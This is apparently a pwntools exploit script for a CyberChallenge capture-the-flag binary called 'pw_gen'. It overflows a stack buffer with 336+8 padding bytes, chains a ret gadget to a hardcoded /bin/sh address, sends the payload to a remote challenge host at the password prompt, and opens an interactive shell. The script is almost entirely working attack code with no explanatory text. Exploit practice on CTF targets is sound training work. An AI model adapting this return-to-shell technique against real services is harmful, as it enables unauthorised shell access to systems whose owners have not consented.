#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template pw_gen
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'pw_gen')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)

binsh = 0x00000000004007A7
offset = 336
rop = ROP(exe)
ret_gadget = rop.find_gadget(['ret'])[0]

payload = flat(
    b"I"*offset + b"I"*8,
    ret_gadget,
    binsh
)

io = remote("securepw.challs.cyberchallenge.it", 9216)
#io = start()

io.sendlineafter(b"password: ", payload)
#io.send(payload)

io.interactive()

